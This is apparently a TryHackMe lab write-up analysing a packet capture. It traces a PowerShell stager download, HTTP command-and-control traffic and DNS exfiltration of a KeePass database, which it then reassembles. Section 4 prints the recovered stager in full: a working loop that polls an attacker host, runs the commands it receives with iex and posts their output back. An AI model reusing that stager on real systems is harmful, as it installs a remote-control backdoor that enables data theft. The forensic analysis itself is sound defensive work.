# 🌐 Network Traffic and Exfiltration

## 1. Overview

`capture.pcapng` holds the delivery of the second stage, the command and control channel, and the exfiltration itself. Read together with the PowerShell log, it closes the chain: a shortcut downloads a stager, the stager polls a C2 for commands and posts their output, the password for the KeePass database comes back in one of those outputs, and the database leaves the host inside DNS queries.

This stage follows the capture in that order.

---

## 2. Lab Objective

* Identify the server that delivers the second stage and what software it runs.
* Recover the stager and read what it does.
* Characterise the C2 channel and decode what it carries.
* Follow the exfiltration channel and reassemble the file that left the host.

---

## 3. Payload Delivery

![Follow HTTP stream of the stager download](./wireshark-http-stream-get-update-stager-response.jpg)

Follow, TCP Stream 109:

```
GET /update HTTP/1.1
Host: files.bpakcaging.xyz
Connection: Keep-Alive

HTTP/1.0 200 OK
Server: SimpleHTTP/0.6 Python/3.10.7
Date: Fri, 13 Jan 2023 17:10:09 GMT
Content-type: application/octet-stream
Content-Length: 522
Last-Modified: Fri, 13 Jan 2023 16:58:33 GMT
```

The `Server` header answers the question of what is hosting the payload: Python's SimpleHTTP, the `http.server` module, on Python 3.10.7. The response is HTTP/1.0 with a 522-byte body, and `Last-Modified` is 16:58:33 GMT, 52 minutes before it was served.

This is the request the shortcut in the previous stage made.

---

## 4. Reading the Stager

The response body is the second stage, in clear PowerShell source:

```powershell
$s='cdn.bpakcaging.xyz:8080';$i='8cce49b0-b86459bb-27fe2489';$p='http://';
$v=Invoke-WebRequest -UseBasicParsing -Uri $p$s/8cce49b0 -Headers @{"X-38d2-8f49"=$i};
while ($true){
  $c=(Invoke-WebRequest -UseBasicParsing -Uri $p$s/b86459bb -Headers @{"X-38d2-8f49"=$i}).Content;
  if ($c -ne 'None') {
    $r=iex $c -ErrorAction Stop -ErrorVariable e;
    $r=Out-String -InputObject $r;
    $t=Invoke-WebRequest -Uri $p$s/27fe2489 -Method POST -Headers @{"X-38d2-8f49"=$i} -Body ([System.Text.Encoding]::UTF8.GetBytes($e+$r -join ' '))
  }
  sleep 0.8
}
```

Line by line:

* `$s='cdn.bpakcaging.xyz:8080'` is the command and control endpoint, on port 8080.
* `$i='8cce49b0-b86459bb-27fe2489'` is the implant identifier, and its three parts are also the three URL paths.
* `$p='http://'` means plain HTTP throughout, with no TLS to inspect or block on content.
* The first request goes to `/8cce49b0` and its result is assigned to `$v`, which is never used again. It is a check-in.
* The loop polls `/b86459bb` for a command. If the content is not the string `None`, it runs the content with `iex`, converts the result to a string with `Out-String`, and posts the output to `/27fe2489` with `-Method POST`.
* `sleep 0.8` sets the polling interval: a little over one request per second, per implant.
* Every request carries the header `X-38d2-8f49` set to the implant id, so the server can tell implants apart and hand each one its own command.

The implant id being both a header value and three URL paths means the same string identifies the host on every request in both directions.

---

## 5. The C2 Channel

![POST requests from the workstation to the C2](./wireshark-c2-post-request-list.jpg)

Filter:

```
http.user_agent == "Mozilla/5.0 (Windows NT; Windows NT 10.0; en-US) WindowsPowerShell/5.1.18362.145" && http.request.method == "POST"
```

42 packets match out of 48858 in the capture. Each one:

* `10.10.182.255` to `159.89.205.40`, destination port 8080
* `POST /27fe2489 HTTP/1.1`, `Host: cdn.bpakcaging.xyz:8080`, `Content-Type: application/x-www-form-urlencoded`
* `X-38d2-8f49: 8cce49b0-b86459bb-27fe2489`
* `User-Agent: Mozilla/5.0 (Windows NT; Windows NT 10.0; en-US) WindowsPowerShell/5.1.18362.145`

That user agent is the default for `Invoke-WebRequest` on Windows PowerShell 5.1, which is what makes the filter work.

![detail of one POST body](./wireshark-post-frame-44467-1522-byte-body.jpg)

Command output leaves the workstation as HTTP POST bodies. The sizes climb from the low hundreds of bytes to tens of kilobytes as larger outputs come back: 127, 167, 274, 283, 331, 367, 371, 483, 537, 803, 1053, 1576, 3071, 3523, 4683, 6290, 14544, 34872.

The 1522-byte body in the screenshot is frame 44467, arriving at epoch 1673630739, which is 17:25:39 GMT. That is one second after the `sq3` script block was logged at 17:25:38.

---

## 6. What the Bodies Contain

Viewed as form data, each body is a space separated list of decimal character codes. Decoded from decimal with a space delimiter, the text appears.

![a 999-byte POST body](./wireshark-post-body-999-bytes-form-view.jpg)

![decoding that body from decimal](./cyberchef-from-decimal-sq3-error-output.jpg)

The 999-byte body decodes to `The term '.\sq3.exe' is not recognized as the name of a cmdlet, function, script file, or operable program. Check the spelling of the name, or if a path was included, verify that the path is correct and try again.`, followed by `Path` and `C:\Users\j.westcott`. One attempt to run `sq3.exe` failed before the working one.

![a 3017-byte POST body](./wireshark-post-body-3017-bytes-form-view.jpg)

![decoding the directory listing](./cyberchef-from-decimal-documents-directory-listing.jpg)

The 3017-byte body decodes to:

```
Directory: C:\Users\j.westcott\Documents

Mode        LastWriteTime      Length Name
----        -------------      ------ ----
d-----      1/13/2023  4:40 PM         Invoices
d-----      1/13/2023  4:40 PM         Old Records
d-----      1/13/2023  4:40 PM         Payroll
-a----      1/13/2023  4:38 PM   2206 protected_data.kdbx
```

This is where the attacker saw the database, and where its size (2206 bytes) is first recorded.

![the Seatbelt help output](./cyberchef-from-decimal-seatbelt-usage-help.jpg)

The 55064-byte body decodes to Seatbelt's help output, which is the largest of the enumeration results.

![the Sticky Notes record decoded](./cyberchef-from-decimal-stickynotes-master-password-record.jpg)

The 1522-byte body decodes to a Sticky Notes record: the first line carries the note id, the text `Master Password` and the value, followed by the note's display metadata and `Path: C:\Users\j.westcott`.

One thing the evidence does not join up: the stager posts `[System.Text.Encoding]::UTF8.GetBytes($e+$r -join ' ')`, raw output bytes, while the bodies on the wire carry decimal character codes. No screenshot shows the step that converts the output to decimal, so it is not recorded here.

---

## 7. Exfiltration over DNS

![tshark listing the exfiltration queries](./tshark-dns-hex-query-names-bpakcaging.jpg)

```
tshark -r /home/ubuntu/Desktop/artefacts/capture.pcapng \
  -Y 'dns.flags.response == 0 && dns.qry.name matches "^[0-9A-Fa-f]+\.bpakcaging\.xyz$"' \
  -T fields -e dns.qry.name > dns_chunks.txt
```

The filter takes only DNS queries, not responses, whose name is a run of hex characters under `bpakcaging.xyz`. The output is a long list of such names, one per line.

![reassembling the chunks into a file](./python-dns-chunk-reassembly-2206-bytes.jpg)

The reassembly script reads `dns_chunks.txt`, matches `([0-9a-f]+)\.bpakcaging\.xyz` on each line, joins the chunks, and writes the bytes with `bytes.fromhex`:

```
Recovered 89 chunks
Output size: 2206 bytes
```

89 chunks of 50 hex characters is 4412 hex characters, which is 2206 bytes, the exact size of `protected_data.kdbx` in the directory listing.

`xxd -l 64 recovered.bin` starts:

```
00000000: 03d9 a29a 67fb 4bb5 0100 0300 0210 0031  ....g.K........1
```

Those first eight bytes are the KeePass KDBX signature.

---

## 8. The Recovered Database

![the reassembled database open in KeePassXC](./keepassxc-company-card-homebanking-entry.jpg)

KeePassXC with the database `protected_data` open. The groups are General, Windows, Network, Internet, eMail, Homebanking and Recycle Bin. There is one entry, in Homebanking: `Company Card`, with attributes for Account Number, CVV, Expiration Date and the name `Quick Logistics LLC`.

The database opened, so the password recovered from the Sticky Notes record was the right one. That closes the chain: the note read through `sq3.exe` is what makes the exfiltrated file readable, and what turns a file transfer into a payment card compromise.

---

## 9. Findings

| Question | Answer |
| --- | --- |
| The two attacker domains | `files.bpakcaging.xyz` for payload hosting, `cdn.bpakcaging.xyz` for command and control |
| Software hosting the payload server | Python SimpleHTTP, `SimpleHTTP/0.6 Python/3.10.7` |
| HTTP method the C2 uses for command output | POST to `/27fe2489` |
| Exfiltration protocol | DNS, hex encoded query names under `bpakcaging.xyz` |
| File type behind the `.kdbx` extension | KeePass database (KDBX): the recovered file starts `03d9 a29a 67fb 4bb5` and opens in KeePassXC |
| Exfiltrated file's password | The Sticky Notes note labelled `Master Password`, decoded from the 1522-byte POST body |
| Card number inside the file | The Homebanking entry `Company Card`, holding the account number, CVV and expiry date for Quick Logistics LLC |

---

## 10. What the Evidence Does Not Show

* The HTTP responses to the `/b86459bb` polls, so the commands themselves are not visible, only their output.
* The step that turned command output into decimal codes.
* What was done with the card details after the database was opened.

---

## 11. Two Clocks

* Packet times are GMT: the `Date:` header on the stager response reads 17:10:09 GMT, and frame 44467 carries epoch 1673630739, which is 17:25:39 GMT.
* PowerShell 4104 `Timestamp` values are host time. The first of them, 17:18:15, falls minutes after the 17:10:09 GMT fetch, so the host clock is close to GMT, but each time in this writeup is labelled with the source it came from.
* The desktop clock in the corner of the VM screenshots reads Sat Nov 7 or Sun Nov 8 and matches none of the log dates, so it is not used anywhere.

---

## 12. Key Takeaways

* A plain Python `http.server` on a normal domain is enough to serve a second stage, and the `Server` header gives it away.
* A beacon that polls every 0.8 seconds with a fixed header and three fixed paths is loud on the wire, but it hides inside ordinary HTTP POSTs.
* Command output encoded as decimal digits defeats content matching that looks for readable text.
* DNS exfiltration is slow but effective: 89 queries carried a whole password database out through a port that is almost never blocked.
* The most valuable file on the host was 2 KB, and it was found because someone reused a note to remember a password.

---

## 13. Lab Environment

* **Platform:** TryHackMe
* **Analysis Tools:** Wireshark, tshark, CyberChef, Python, KeePassXC
* **Artefact:** `capture.pcapng`
* **Focus:** Command and control traffic, DNS exfiltration and file reassembly

---

## 14. Disclaimer

This project was conducted in a controlled cybersecurity learning environment for educational and defensive security analysis purposes.
